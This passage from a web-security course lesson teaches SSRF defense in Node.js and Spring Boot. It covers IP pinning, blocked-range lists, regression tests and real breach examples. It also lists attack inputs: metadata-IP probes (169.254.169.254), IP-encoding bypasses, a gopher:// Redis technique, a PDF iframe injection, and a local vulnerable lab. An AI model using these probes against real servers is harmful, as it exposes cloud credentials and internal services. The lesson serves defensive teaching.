  <div class="lz-layer"><span class="lz-k">Layer 3 · DNS + IP Pinning + No Redirect</span><span class="lz-v">Resolve ALL A/AAAA records via <code>dns.lookup(host, { all: true })</code>. Reject every IPv4/IPv6 private, loopback, CGNAT, link-local, multicast, NAT64, and IPv4-mapped IPv6 range. Pin the verified IP directly into the socket's <code>lookup</code> hook, disable auto-redirects (<code>3xx</code>), and cap timeout + <code>maxBytes</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Cloud &amp; Internal Auth</span><span class="lz-v">Enforce <strong>AWS IMDSv2</strong> (disable IMDSv1, set <code>HttpPutResponseHopLimit=1</code> where possible), follow least-privilege IAM roles, and require authentication on internal admin/Redis/DB endpoints (zero-trust internal network).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 5 · Network Egress Firewall</span><span class="lz-v">Route untrusted outbound fetches (link previews, webhooks, PDF renderers) through an isolated egress proxy or dedicated subnet whose firewall drops all outbound traffic to RFC 1918, <code>127.0.0.0/8</code>, and <code>169.254.0.0/16</code>.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-1-ssrf-a2.webp" alt="Comparison between fragile SSRF denylists (bypassed by IP encodings, HTTP redirects, and DNS rebinding) versus defense-in-depth SSRF protection (strict allowlist, DNS resolution with IP pinning, blocked redirects, IMDSv2 session tokens, and egress firewall isolation)."></p>
<p><em>Above:</em> fragile denylists (left) vs. defense-in-depth SSRF protection (right). Notice how application-level allowlisting + IP pinning works together with cloud IMDSv2 and network egress firewalls so no single mistake opens the vault.</p>

<p><strong>Two cases you must distinguish in architecture reviews:</strong></p>
<ul>
  <li><strong>Case A — Known destinations (partner APIs such as Stripe API / VNPay API, Slack incoming webhooks, CDN origins):</strong> ALWAYS enforce a strict <strong>Hostname Allowlist</strong> (exact match in a <code>Set</code>, never substring/prefix regex), PLUS still block redirects and check resolved IPs in case a partner DNS record is compromised.</li>
  <li><strong>Case B — Arbitrary public URLs (Link Preview, RSS reader, user-registered webhooks):</strong> You cannot list every website on Earth in advance. Here Layer 3 (<code>https:</code> + port <code>443</code> + full IPv4/IPv6 CIDR rejection + socket IP pinning + block redirects + timeout/size limit) combined with Layer 4 (IMDSv2) and Layer 5 (isolated egress proxy/firewall) is mandatory.</li>
</ul>

<p><em>Quick syntax note before reading Demo 3:</em> three Node.js idioms power our zero-dependency validator:</p>
<ul>
  <li><strong>Unsigned 32-bit bitwise mask for IPv4 CIDR:</strong> <code>const mask = prefixLen === 0 ? 0 : (~0 &lt;&lt; (32 - prefixLen)) &gt;&gt;&gt; 0;</code> — in JavaScript, bitwise operators return <em>signed</em> 32-bit integers, so adding <code>&gt;&gt;&gt; 0</code> converts the bitmask to an <em>unsigned</em> 32-bit integer (e.g., <code>/16</code> becomes <code>0xffff0000</code>), letting us check <code>(ipNum &amp; mask) === (baseNum &amp; mask)</code> with zero external packages.</li>
  <li><strong>Custom <code>lookup</code> hook in <code>node:http</code> / <code>node:https</code>:</strong> passing <code>lookup: (_host, opts, cb) =&gt; { if (typeof opts === 'function') return opts(null, address, family); if (opts?.all) return cb(null, [{ address, family }]); cb(null, address, family); }</code> (with <code>address = target.pinned.address</code>, <code>family = target.pinned.family</code>) forces Node's TCP socket to connect <em>straight to the already-validated IP</em> while preserving the original hostname in the <code>Host</code> header and TLS SNI certificate check! Notice the <code>if (opts?.all)</code> branch is mandatory on <strong>Node.js 20+</strong>: starting in Node 20, <code>net.connect</code> (via <code>autoSelectFamily</code>) invokes <code>lookup</code> with <code>opts.all = true</code> and expects an <em>array</em> of <code>{ address, family }</code> objects — omitting that branch throws <code>ERR_INVALID_IP_ADDRESS</code> (see lines 226–236 of Demo 3).</li>
  <li><strong>Entrypoint guard:</strong> <code>if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href)</code> lets Demo 3 run its 8 live cases when executed directly (<code>node 03-...mjs</code> on macOS, Linux, or Windows) while staying quiet when Demo 4 imports <code>safeFetch</code> and <code>isBlockedIp</code> for automated tests.</li>
</ul>

<p>Here are the core functions of <strong>Demo 3</strong> (<code>chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code>) — note the <code>// TODO (Bai tap Thuc hanh)</code> marker inside <code>safeFetch</code> that you will extend in the Practice section:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</span>
<span class="tok-comment">// Run: node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</span>
import dns from 'node:dns/promises';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';

const BLOCKED_IPV4_CIDRS = [
  ['0.0.0.0', 8], ['10.0.0.0', 8], ['100.64.0.0', 10], ['127.0.0.0', 8],
  ['169.254.0.0', 16], ['172.16.0.0', 12], ['192.0.0.0', 24], ['192.0.2.0', 24],
  ['192.168.0.0', 16], ['198.18.0.0', 15], ['198.51.100.0', 24],
  ['203.0.113.0', 24], ['224.0.0.0', 4], ['240.0.0.0', 4],
];

export function isBlockedIp(rawIp) {
  const ip = String(rawIp || '').trim().replace(/^&#92;[|&#92;]$/g, '');
  const version = net.isIP(ip);
  if (version === 4) {
    const num = ipv4ToUint32(ip);
    if (num === null) return true;
    return BLOCKED_IPV4_CIDRS.some(([base, prefix]) =&gt; inIpv4Cidr(num, base, prefix));
  }
  if (version === 6) {
    const g = expandIpv6(ip);
    if (!g) return true;
    if (g.every((x) =&gt; x === 0) || (g.slice(0, 7).every((x) =&gt; x === 0) &amp;&amp; g[7] === 1)) return true;
    <span class="tok-comment">// Unwrap IPv4-mapped IPv6 (::ffff:0:0/96) &amp; NAT64 (64:ff9b::/96) and re-check via IPv4 rules</span>
    const isV4Mapped = g.slice(0, 5).every((x) =&gt; x === 0) &amp;&amp; g[5] === 0xffff;
    const isNat64 = g[0] === 0x0064 &amp;&amp; g[1] === 0xff9b &amp;&amp; g[2] === 0 &amp;&amp; g[3] === 0 &amp;&amp; g[4] === 0 &amp;&amp; g[5] === 0;
    if (isV4Mapped || isNat64) {
      const v4 = ((g[6] &gt;&gt;&gt; 8) &amp; 255) + '.' + (g[6] &amp; 255) + '.' + ((g[7] &gt;&gt;&gt; 8) &amp; 255) + '.' + (g[7] &amp; 255);
      return isBlockedIp(v4);
    }
    if ((g[0] &amp; 0xfe00) === 0xfc00) return true; <span class="tok-comment">// fc00::/7 (ULA)</span>
    if ((g[0] &amp; 0xffc0) === 0xfe80) return true; <span class="tok-comment">// fe80::/10 (Link-Local)</span>
    if ((g[0] &amp; 0xff00) === 0xff00) return true; <span class="tok-comment">// ff00::/8 (Multicast)</span>
    return false;
  }
  return true; <span class="tok-comment">// Fail-closed on invalid input</span>
}

export async function validateAndPinTarget(rawUrl, options = {}) {
  const {
    allowedProtocols = new Set(['https:']),
    allowedPorts = new Set([443]),
    allowedHosts = null,
    resolveHost = (hostname) =&gt; dns.lookup(hostname, { all: true, verbatim: true }),
  } = options;

  let parsed;
  try { parsed = new URL(rawUrl); } catch {
    throw new SsrfBlockedError('INVALID_URL', 'Invalid URL syntax: ' + rawUrl);
  }
  if (!allowedProtocols.has(parsed.protocol)) {
    throw new SsrfBlockedError('PROTOCOL_NOT_ALLOWED', 'Protocol not allowed: ' + parsed.protocol);
  }
  if (parsed.username || parsed.password) {
    throw new SsrfBlockedError('CREDENTIALS_IN_URL', 'Embedded userinfo (user:pass@) is forbidden');
  }
  const hostname = parsed.hostname.toLowerCase().replace(/^&#92;[|&#92;]$/g, '');
  const port = parsed.port ? Number(parsed.port) : parsed.protocol === 'https:' ? 443 : 80;
  if (!allowedPorts.has(port)) throw new SsrfBlockedError('PORT_NOT_ALLOWED', 'Port not allowed: ' + port);
  if (allowedHosts &amp;&amp; !allowedHosts.has(hostname)) {
    throw new SsrfBlockedError('HOST_NOT_ALLOWLISTED', 'Host not in allowlist: ' + hostname);
  }

  const ipVersion = net.isIP(hostname);
  const records = ipVersion ? [{ address: hostname, family: ipVersion }] : await resolveHost(hostname);
  if (!Array.isArray(records) || records.length === 0) {
    throw new SsrfBlockedError('DNS_EMPTY', 'DNS returned no records for ' + hostname);
  }
  for (const rec of records) {
    if (isBlockedIp(rec.address)) {
      throw new SsrfBlockedError('BLOCKED_IP_RANGE', 'Resolved IP ' + rec.address + ' for ' + hostname + ' is in a blocked private/metadata range');
    }
  }
  <span class="tok-comment">// Pin the first verified IP so the outbound socket cannot re-resolve DNS (stops DNS rebinding)</span>
  return { parsed, hostname, port, pinned: records[0] };
}
<span class="tok-comment">// safeFetch() wires validateAndPinTarget() into https.request({ lookup: ... }), blocks 3xx redirects,</span>
<span class="tok-comment">// enforces timeoutMs + maxBytes, and leaves a TODO hook for Content-Type allowlisting.</span></code></pre>
<p>Real output from running <code>node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code>:</p>
<div class="out">PASS  | 1. Allowlisted partner (pinned public IP)
      -&gt; HTTP 200 (pinned 93.184.216.34) body={"partner":"docs.partner.example","title":"Lab B301 Safety Rules"}
BLOCK | 2. Cloud Metadata IP (169.254.169.254)
      -&gt; [BLOCKED_IP_RANGE] Resolved IP 169.254.169.254 for 169.254.169.254 is in a blocked private/metadata range
BLOCK | 3. Decimal IP bypass (2130706433)
      -&gt; [BLOCKED_IP_RANGE] Resolved IP 127.0.0.1 for 127.0.0.1 is in a blocked private/metadata range
BLOCK | 4. IPv4-mapped IPv6 ([::ffff:169.254.169.254])
      -&gt; [BLOCKED_IP_RANGE] Resolved IP ::ffff:a9fe:a9fe for ::ffff:a9fe:a9fe is in a blocked private/metadata range
BLOCK | 5. file:// scheme injection
      -&gt; [PROTOCOL_NOT_ALLOWED] Protocol not allowed: file:
BLOCK | 6. Non-allowlisted Redis port (6379)
      -&gt; [PORT_NOT_ALLOWED] Port not allowed: 6379
BLOCK | 7. Domain resolving to Cloud IMDS IP
      -&gt; [BLOCKED_IP_RANGE] Resolved IP 169.254.169.254 for evil-rebind.example is in a blocked private/metadata range
BLOCK | 8. HTTP 302 redirect to metadata
      -&gt; [REDIRECT_BLOCKED] Redirect (302 -&gt; http://169.254.169.254/latest/meta-data/) is blocked</div>

<div class="note-ct"><strong>Lesson from a real student production project:</strong> In the project's internal bug log (02/07/2026), browser calls to the third-party GIPHY API were moved behind a backend proxy route (<code>/api/v1/gifs</code> in <code>src/routes/gifs.routes.ts</code>) so the API key stayed server-side as a runtime environment variable instead of leaking into the frontend bundle. That is the right pattern — <em>provided the proxy hardcodes the upstream base URL</em> and forwards only validated search parameters, never a client-chosen destination URL! Similarly, another entry in the same bug log (14/11/2026, on upload validation) recorded an architecture rule worth memorizing here too: every path that brings external files into your server — including "import from URL" — must pass shared central guards (SSRF validation first, then real file-type and size checks in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</div>

<h3>5. In Node.js (Express &amp; local curl lab) — and Over in Spring Boot (Java)</h3>
<p>Wiring <code>safeFetch</code> into an Express route takes less than twenty lines (illustrative Express snippet — not executed in this lesson; same behavior as Demo 3 above):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Express route handler (illustrative — not executed here; same behavior as Demo 3)</span>
import express from 'express';
import { safeFetch, SsrfBlockedError } from './security/safeFetch.mjs';

const router = express.Router();
const ALLOWED_PREVIEW_HOSTS = new Set(['docs.labflow-partner.example', 'cdn.labflow-partner.example']);

router.post('/api/fetch-preview', async (req, res) =&gt; {
  const { url } = req.body ?? {};
  if (typeof url !== 'string' || url.length &gt; 2048) {
    return res.status(400).json({ error: 'INVALID_URL' });
  }
  try {
    const result = await safeFetch(url, {
      allowedProtocols: new Set(['https:']),
      allowedPorts: new Set([443]),
      allowedHosts: ALLOWED_PREVIEW_HOSTS, <span class="tok-comment">// Omit only if arbitrary public URLs are truly required</span>
      timeoutMs: 2500,
      maxBytes: 64 * 1024,
    });
    return res.json({ status: result.status, preview: result.body.slice(0, 300) });
  } catch (err) {
    if (err instanceof SsrfBlockedError) {
      <span class="tok-comment">// Do NOT echo internal resolved IPs or error details back to the attacker!</span>
      return res.status(403).json({ error: 'URL_NOT_ALLOWED' });
    }
    return res.status(502).json({ error: 'UPSTREAM_UNAVAILABLE' });
  }
});</code></pre>
<p>Notice one subtle security detail in the <code>catch</code> block above: return a generic <code>403 URL_NOT_ALLOWED</code> to the client and write the exact reason (<code>err.code</code>, blocked IP) only to your server logs (Chapter 9). If you echo back raw TCP error messages like <code>ECONNREFUSED 10.0.1.15:6379</code> vs <code>ETIMEDOUT 10.0.1.99:6379</code>, you turn your error handler into an internal port scanner!</p>
<p>Want to test SSRF with real HTTP sockets and <code>curl</code> on your own laptop? Run the optional local lab script <code>node chay/sec-6-1-ssrf/05-lab-http-cuc-bo.mjs</code>, which starts two local servers strictly on loopback: <code>127.0.0.1:18561</code> is the <strong>vulnerable LabFlow app</strong> receiving your <code>curl</code> request (<code>POST /api/fetch-preview</code>), while <code>127.0.0.1:18562</code> is the <strong>mock metadata service</strong> (the internal SSRF target that <code>:18561</code> fetches on your behalf). Fire the printed <code>curl</code> command against <code>127.0.0.1:18561/api/fetch-preview</code>, observe the leaked response from <code>:18562</code>, and press <code>Ctrl+C</code> when done.</p>

<p><strong>Over in Spring Boot (Java):</strong> Java backends often use <code>RestTemplate</code>, <code>RestClient</code>, <code>WebClient</code>, or JDK <code>java.net.http.HttpClient</code>. By default, Apache HttpClient / <code>RestTemplate</code> may follow redirects automatically, and validating <code>InetAddress</code> separately before calling JDK <code>HttpClient</code> or <code>RestClient</code> still leaves a DNS rebinding gap unless you pin DNS resolution inside the HTTP client's transport (e.g., Apache HttpClient 5's custom <code>DnsResolver</code> or OkHttp's <code>Dns</code> interface). Below is an illustrative Spring Boot 3 guard paired with <code>HttpClient.Redirect.NEVER</code> (illustrative Java snippet — not executed here; <strong>equivalent to Demo 3 only at the allowlist + no-redirect + IP-range layer, and does NOT pin IP against DNS rebinding</strong> because JDK <code>java.net.http.HttpClient</code> re-resolves DNS on connect):</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Java 17+ (illustrative — not executed here)</span>
<span class="tok-comment">// Covers allowlist + IP-range check + blocking 3xx redirects; does NOT pin IP against DNS rebinding!</span>
<span class="tok-comment">// For full DNS rebinding defense in Java, inject a custom Apache HttpClient 5 DnsResolver or use an egress proxy.</span>
package vn.labflow.security;

import java.net.InetAddress;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Duration;
import java.util.Arrays;
import java.util.Set;
import org.springframework.stereotype.Service;

@Service
public class SafeUrlFetcher {
  private static final Set&lt;String&gt; ALLOWED_HOSTS = Set.of("docs.labflow-partner.example");

  <span class="tok-comment">// NEVER follow 3xx redirects automatically (prevents hop #2; 3xx responses are rejected below)</span>
  private final HttpClient client = HttpClient.newBuilder()
      .followRedirects(HttpClient.Redirect.NEVER)
      .connectTimeout(Duration.ofSeconds(2))
      .build();

  public String fetchAllowedJson(String rawUrl) throws Exception {
    URI uri = URI.create(rawUrl);
    if (!"https".equalsIgnoreCase(uri.getScheme())) throw new SecurityException("HTTPS_ONLY");
    if (uri.getUserInfo() != null) throw new SecurityException("NO_USERINFO");

    String host = uri.getHost() == null ? "" : uri.getHost().toLowerCase();
    int port = uri.getPort() == -1 ? 443 : uri.getPort();
    if (port != 443 || !ALLOWED_HOSTS.contains(host)) throw new SecurityException("HOST_OR_PORT_BLOCKED");

    for (InetAddress addr : InetAddress.getAllByName(host)) {
      if (isBlockedAddress(addr)) throw new SecurityException("PRIVATE_OR_METADATA_IP");
    }

    <span class="tok-comment">// NOTE: JDK HttpClient re-resolves DNS inside send() -&gt; still vulnerable to DNS rebinding</span>
    <span class="tok-comment">// for untrusted public domains! Pin DNS with Apache HttpClient 5 DnsResolver in production.</span>
    HttpRequest req = HttpRequest.newBuilder(uri).timeout(Duration.ofSeconds(3)).GET().build();
    HttpResponse&lt;String&gt; res = client.send(req, HttpResponse.BodyHandlers.ofString());
    if (res.statusCode() &gt;= 300 &amp;&amp; res.statusCode() &lt; 400) throw new SecurityException("REDIRECT_BLOCKED");
    return res.body();
  }

  private boolean isBlockedAddress(InetAddress addr) throws Exception {
    if (addr.isAnyLocalAddress() || addr.isLoopbackAddress() || addr.isLinkLocalAddress()
        || addr.isSiteLocalAddress() || addr.isMulticastAddress()) return true;
    byte[] b = addr.getAddress();
    <span class="tok-comment">// JDK converts IPv4-mapped IPv6 (::ffff:0:0/96) to 4-byte Inet4Address automatically,</span>
    <span class="tok-comment">// but NAT64 (64:ff9b::/96) stays 16 bytes -&gt; unwrap the trailing 4 bytes and re-check as IPv4</span>
    if (b.length == 16 &amp;&amp; (b[0] &amp; 0xFF) == 0x00 &amp;&amp; (b[1] &amp; 0xFF) == 0x64
        &amp;&amp; (b[2] &amp; 0xFF) == 0xFF &amp;&amp; (b[3] &amp; 0xFF) == 0x9B
        &amp;&amp; Arrays.equals(Arrays.copyOfRange(b, 4, 12), new byte[8])) {
      return isBlockedAddress(InetAddress.getByAddress(Arrays.copyOfRange(b, 12, 16)));
    }
    <span class="tok-comment">// Also block IPv4 CGNAT 100.64.0.0/10 and IPv6 ULA fc00::/7 explicitly</span>
    if (b.length == 4 &amp;&amp; (b[0] &amp; 0xFF) == 100 &amp;&amp; ((b[1] &amp; 0xFF) &amp; 0xC0) == 64) return true;
    if (b.length == 16 &amp;&amp; ((b[0] &amp; 0xFE) == 0xFC)) return true;
    return false;
  }
}</code></pre>
<p><em>Quick Java syntax note:</em> <code>@Service</code> registers <code>SafeUrlFetcher</code> as a Spring-managed bean injected into controllers; <code>HttpClient.Redirect.NEVER</code> disables automatic 3xx following; <code>b[0] &amp; 0xFF</code> converts Java's <em>signed</em> <code>byte</code> (<code>-128..127</code>) into an unsigned <code>0..255</code> integer so comparing against <code>100</code> or <code>169</code> works accurately.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — trusting only <code>InetAddress.isSiteLocalAddress()</code> in Java (or leaving redirects on in <code>RestTemplate</code> / Axios).</strong> In Java, <code>isSiteLocalAddress()</code> covers RFC 1918 IPv4 (<code>10/8</code>, <code>172.16/12</code>, <code>192.168/16</code>) but does <em>not</em> cover Carrier-Grade NAT (<code>100.64.0.0/10</code>, widely used in Kubernetes/Tailscale/cloud overlays), IPv6 Unique Local Addresses (<code>fc00::/7</code>), or cloud metadata unless you also check <code>isLinkLocalAddress()</code>. And if you allow arbitrary public hosts, remember that <code>java.net.http.HttpClient</code> resolves DNS again on connect — pair it with Apache HttpClient 5's custom <code>DnsResolver</code> or an isolated egress proxy to close DNS rebinding completely.</p></div>

<h3>6. Attacker's lens: real SSRF incidents, Blind SSRF, detection, and Chapter 6 map</h3>
<p>SSRF is not a theoretical classroom exercise — it has caused some of the highest-impact cloud and enterprise breaches in modern web history:</p>
<ul>
  <li><strong>Capital One (2019 — AWS EC2 IMDSv1 SSRF):</strong> According to Capital One's official 2019 breach disclosure and U.S. Department of Justice court filings, an attacker exploited a misconfigured Web Application Firewall running on AWS EC2 via SSRF to query the EC2 Instance Metadata Service (<code>169.254.169.254</code>, IMDSv1). The metadata endpoint returned temporary credentials for an overly permissive IAM role attached to that instance, which the attacker used to list and exfiltrate S3 buckets holding personal information of over 100 million individuals in the United States and Canada. AWS launched <strong>IMDSv2</strong> in November 2019, and this breach helped draw wide industry attention to SSRF; in the 2021 edition, OWASP added SSRF as <strong>A10:2021</strong> based on the community survey (later folded into A01:2025 Broken Access Control).</li>
  <li><strong>Microsoft Exchange Server — ProxyLogon (2021, CVE-2021-26855):</strong> Published by Microsoft Security Response Center and tracked in NVD, CVE-2021-26855 was a pre-authentication SSRF flaw in Microsoft Exchange Server. Unauthenticated attackers sent crafted HTTP requests that Exchange forwarded internally to its own privileged backend services, and chained it with CVE-2021-27065 (arbitrary file write) to achieve full Remote Code Execution (RCE) on numerous on-premise mail servers worldwide.</li>
</ul>

<p><strong>Advanced SSRF variants you should recognize (and expect in technical interviews):</strong></p>
<ul>
  <li><strong>Blind SSRF:</strong> Your server fetches the attacker's URL (for example, sending a webhook notification or logging a referrer URL), but <strong>never returns the fetched body</strong> to the attacker. Is Blind SSRF harmless? <em>No!</em> Attackers still exploit it in three ways: (1) <strong>Out-of-Band (OOB) confirmation</strong> — pointing the URL at an attacker-controlled DNS/HTTP listener (like Burp Collaborator or <code>interactsh</code>) to prove the server reaches out and inspect its <code>User-Agent</code> / IP; (2) <strong>Internal port scanning via timing</strong> — closed ports return <code>ECONNREFUSED</code> in milliseconds while firewalled ports hang until timeout; and (3) <strong>Blind state-changing requests</strong> — hitting unauthenticated internal admin endpoints (like <code>POST http://127.0.0.1:8080/internal/flush-cache</code> or internal Elasticsearch/Redis actions if non-HTTP schemes like <code>gopher://</code> are permitted). What is <code>gopher://</code>? It is a legacy protocol that lets an attacker embed raw arbitrary TCP bytes inside a URL — enough to send native Redis or SMTP commands directly to internal ports — which is why restricting your allowlist strictly to <code>https:</code> eliminates that entire attack class at once.</li>
  <li><strong>Headless browser / PDF generator SSRF:</strong> If you use Puppeteer, Playwright, or <code>wkhtmltopdf</code> to turn user-supplied HTML into a PDF invoice, an attacker can inject <code>&lt;iframe src="http://169.254.169.254/latest/meta-data/"&gt;</code> — and the PDF itself literally renders the stolen cloud metadata onto page 1! Always sanitize HTML (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>), block network requests in Puppeteer's request interceptor, and run the PDF worker in a locked-down container with zero metadata/internal network access.</li>
  <li><strong>Container &amp; Kubernetes nuances:</strong> On AWS EC2 running Docker containers, <code>HttpPutResponseHopLimit</code> is typically <code>1</code> (check your AMI or launch template — some AMIs such as Amazon Linux 2023 default to <code>2</code>). When set to <code>1</code>, a container sitting behind a NAT bridge (which adds 1 extra network hop) cannot even fetch an IMDSv2 token unless an admin raises the hop limit to <code>2</code>. Never blindly raise the hop limit without understanding the blast radius — on Kubernetes/EKS, prefer <strong>IRSA</strong> (<em>IAM Roles for Service Accounts</em>) or <strong>EKS Pod Identity</strong>, which assign each pod its own least-privilege IAM role instead of sharing the EC2 node's host role via IMDS.</li>
</ul>

<p><strong>How security engineers detect and test SSRF systematically:</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Audit every outbound sink</span><span class="lz-d">Search your codebase for <code>fetch(</code>, <code>axios</code>, <code>got</code>, <code>http.request</code>, Puppeteer <code>page.goto</code>, <code>RestTemplate</code>, <code>WebClient</code>, and trace whether any part of the URL comes from user input.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Manual local lab probes</span><span class="lz-d">On your local lab, test decimal/hex/IPv6 loopback, <code>169.254.169.254</code>, <code>file://</code>, embedded <code>user@host</code>, a local HTTP 302 redirector, and response-time differences for Blind SSRF.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">SAST &amp; DAST tooling</span><span class="lz-d">Run Semgrep SSRF rules in CI to flag unvalidated outbound fetches, and test staging with OWASP ZAP or Burp Collaborator OOB callbacks (covered in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">CI regression &amp; cloud audit</span><span class="lz-d">Run automated unit tests (Demo 4 below) on every PR and verify cloud Terraform/AWS CLI settings enforce <code>HttpTokens=required</code> (IMDSv2) plus egress firewall rules.</span></div>
</div>

<p><strong>Where this lesson sits in Chapter 6:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle">SSRF — Server-Side Request Forgery (This lesson)</div><div class="lz-nsub">Stopping your server from fetching cloud metadata (<code>169.254.169.254</code>) or private internal services on an attacker's behalf.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Safe file uploads</a></div><div class="lz-nsub">Once your server accepts files (directly or via import-from-URL), verifying real file magic bytes, size limits, and safe R2/S3 storage.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Dangerous parsing: XML, YAML, deserialisation</a></div><div class="lz-nsub">How XML External Entities (XXE) can trigger SSRF from inside an XML parser, alongside unsafe YAML/deserialisation and prototype pollution.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Denial of service in your own code</a></div><div class="lz-nsub">Why capping response size (<code>maxBytes</code>), timeouts, and avoiding catastrophic regexes (ReDoS) protects server availability.</div></div></div>
</div>

<h3>7. Lock it down with automated SSRF regression tests</h3>
<p>A security fix without regression tests is a ticking time bomb — one refactor six months later can accidentally replace <code>safeFetch</code> with plain <code>fetch</code> or drop IPv6 checks. <strong>Demo 4</strong> (<code>chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code>) uses Node's built-in <code>node:test</code> runner (zero dependencies) to verify all eight critical SSRF boundaries on every commit:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</span>
<span class="tok-comment">// Run: node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</span>
import assert from 'node:assert/strict';
import test from 'node:test';
import { isBlockedIp, safeFetch, SsrfBlockedError, validateAndPinTarget } from './03-phong-thu-ssrf-chuan-production.mjs';

test('1. Blocks private IPv4, loopback, CGNAT, and cloud metadata 169.254.169.254', () =&gt; {
  for (const ip of ['0.0.0.0', '10.0.0.1', '100.64.0.1', '127.0.0.1', '169.254.169.254', '172.16.0.1', '192.168.1.10']) {
    assert.equal(isBlockedIp(ip), true);
  }
  assert.equal(isBlockedIp('93.184.216.34'), false);
});

test('2. Blocks IPv6 loopback, ULA, link-local, NAT64, and IPv4-mapped IPv6', () =&gt; {
  for (const ip of ['::', '::1', 'fc00::1', 'fe80::1', '::ffff:127.0.0.1', '::ffff:169.254.169.254', '64:ff9b::169.254.169.254']) {
    assert.equal(isBlockedIp(ip), true);
  }
});

test('7. Pins validated IP against DNS rebinding and rejects mixed public+private DNS answers', async () =&gt; {
  let calls = 0;
  const target = await validateAndPinTarget('https://partner.example/data', {
    resolveHost: async () =&gt; {
      calls += 1;
      return [{ address: calls === 1 ? '93.184.216.34' : '169.254.169.254', family: 4 }];
    },
  });
  assert.equal(calls, 1);
  assert.equal(target.pinned.address, '93.184.216.34');
  await assert.rejects(
    () =&gt; validateAndPinTarget('https://dual.example/data', {
      resolveHost: async () =&gt; [{ address: '93.184.216.34', family: 4 }, { address: '10.0.0.5', family: 4 }],
    }),
    (err) =&gt; err instanceof SsrfBlockedError &amp;&amp; err.code === 'BLOCKED_IP_RANGE'
  );
});
<span class="tok-comment">// Full suite of 8 tests lives in chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</span></code></pre>
<p>Real output from running <code>node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code>:</p>
<div class="out">✔ 1. Blocks private IPv4, loopback, CGNAT, and cloud metadata 169.254.169.254 (1.018709ms)
✔ 2. Blocks IPv6 loopback, ULA, link-local, NAT64, and IPv4-mapped IPv6 (4.941375ms)
✔ 3. Blocks obfuscated IP encodings (decimal, shorthand, hex, octal) (0.569875ms)
✔ 4. Blocks forbidden protocols and embedded userinfo credentials (0.182084ms)
✔ 5. Enforces hostname allowlist and port allowlist (0.138792ms)
✔ 6. Blocks HTTP 302 redirect to metadata even from an allowlisted host (0.242917ms)
✔ 7. Pins validated IP against DNS rebinding and rejects mixed public+private DNS answers (0.692916ms)
✔ 8. Allows valid allowlisted target and enforces response size cap (maxBytes) (0.265625ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 85.280375</div>

<h3>8. How teams handle SSRF in production</h3>
<p>When you review a pull request at a software company (such as during your OJT or as a backend engineer), run through this six-item production checklist whenever a ticket introduces outbound HTTP requests:</p>
<ol>
  <li><strong>Challenge the feature design first:</strong> Can the client pass an ID or predefined key instead of a raw URL? Never accept a full URL if a hardcoded base URL + allowlisted path/query parameter solves the requirement.</li>
  <li><strong>Centralize outbound fetches:</strong> Ban raw <code>fetch(userUrl)</code> / <code>axios.get(userUrl)</code> via ESLint/Semgrep rules; require every developer to call one reviewed shared utility (like <code>safeFetch</code>) with strict protocol, port, IP pinning, no redirects, timeout, and <code>maxBytes</code>.</li>
  <li><strong>Isolate untrusted fetches at the network layer:</strong> Run webhook dispatchers, link-preview workers, and PDF renderers in a dedicated container/subnet with an egress proxy (e.g., Envoy/Squid/Smokescreen) whose firewall blocks RFC 1918, loopback, and <code>169.254.0.0/16</code>.</li>
  <li><strong>Enforce IMDSv2 in Infrastructure-as-Code:</strong> On AWS EC2, set <code>http_tokens = "required"</code> and <code>http_put_response_hop_limit = 1</code> in Terraform/CloudFormation, and attach least-privilege IAM roles (never grant <code>s3:*</code> across all buckets!).</li>
  <li><strong>Zero-trust internal services:</strong> Never leave Redis, internal admin APIs, or metrics endpoints unauthenticated just because they live inside a private VPC or Docker network.</li>
  <li><strong>Sanitize errors and responses:</strong> Return generic error codes (<code>403</code>/<code>502</code>) without leaking internal IPs or TCP errors, and validate the upstream <code>Content-Type</code> before passing content back to browsers (prevents turning your proxy into Stored/Reflected XSS!).</li>
</ol>

